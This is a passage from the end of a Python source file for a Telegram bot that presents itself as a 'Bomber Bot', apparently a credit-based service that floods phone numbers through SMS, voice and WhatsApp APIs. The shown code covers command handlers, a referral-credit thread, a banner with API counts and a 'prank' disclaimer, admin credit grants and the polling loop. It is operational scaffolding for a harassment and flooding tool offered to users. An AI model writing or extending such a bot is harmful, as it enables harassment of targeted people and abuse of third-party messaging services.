@bot.message_handler(commands=['help'])
def command_help(message):
    handle_help(types.CallbackQuery(id="1", from_user=message.from_user, message=message, data="help"))


@bot.message_handler(commands=['admin'])
def command_admin(message):
    handle_admin_panel(types.CallbackQuery(id="1", from_user=message.from_user, message=message, data="admin_panel"))


# ==================== BACKGROUND THREADS ====================
def check_referral_credits():
    while True:
        try:
            with _connect() as conn:
                cur = conn.cursor()
                cur.execute('''
                    SELECT r.referrer_id, r.referred_id
                    FROM referrals r
                    JOIN users u ON r.referred_id = u.user_id
                    WHERE r.credit_claimed = 0 AND u.is_approved = 1
                    LIMIT 10
                ''')
                rows = cur.fetchall()
            for referrer_id, referred_id in rows:
                if not claim_referral_credit(referrer_id, referred_id):
                    continue
                try:
                    ref_user = get_user(referred_id)
                    ref_name = ref_user[2] if ref_user else "Unknown"
                    bot.send_message(
                        referrer_id,
                        f"🎉 *REFERRAL CREDIT EARNED!*\n\n"
                        f"User *{ref_name}* joined using your link!\n"
                        f"You received *1 credit*!\n\n{BRAND_NAME} | {DEV_NAME}",
                        parse_mode='Markdown',
                    )
                except Exception:
                    pass
        except Exception as e:
            print(f"referral thread error: {e}")
        time.sleep(30)


# ==================== BANNER ====================
def print_banner():
    total_apis = len(SMS_APIS) + len(WHATSAPP_APIS) + len(VOICE_APIS)
    banner = rf"""
╔══════════════════════════════════════════════════════════╗
║     {BRAND_NAME}
║     Developer: {DEV_NAME}
║
║     ⚠️  Prank Service — Use Responsibly  ⚠️
║         NOT for harassment or illegal activities
╚══════════════════════════════════════════════════════════╝
    """
    print(banner)
    print("⚡ Python Bomber Bot v2.2 (force-join + maintenance + button colours)")
    print(f"📊 Total APIs loaded: {total_apis}")
    print(f"📱 SMS APIs: {len(SMS_APIS)}")
    print(f"📞 Voice APIs: {len(VOICE_APIS)}")
    print(f"💬 WhatsApp APIs: {len(WHATSAPP_APIS)}")
    print("=" * 60)


# ==================== MAIN ====================
if __name__ == "__main__":
    print_banner()
    init_db()

    for admin_id in ADMIN_IDS:
        create_user(admin_id, "admin", "Admin")
        update_user_credits(admin_id, 9997)

    start_health_server()

    threading.Thread(target=check_referral_credits, daemon=True).start()

    try:
        me = bot.get_me()
        print(f"🤖 Bot starting: @{me.username}")
    except Exception as e:
        print(f"❌ get_me failed — check BOT_TOKEN: {e}")
        raise
    print(f"👑 Admin IDs: {ADMIN_IDS}")
    print(f"📢 Force Join Channel: {get_setting('force_join_channel', CHANNEL_ID)}")
    print(f"🚪 Force Join: {'ON' if is_force_join() else 'OFF'}")
    print(f"🛠 Maintenance: {'ON' if is_maintenance() else 'OFF'}")
    print("=" * 60)

    while True:
        try:
            bot.infinity_polling(skip_pending=True, timeout=60, long_polling_timeout=50)
        except Exception as e:
            print(f"❌ polling crashed: {e} — restarting in 5s")
            time.sleep(5)
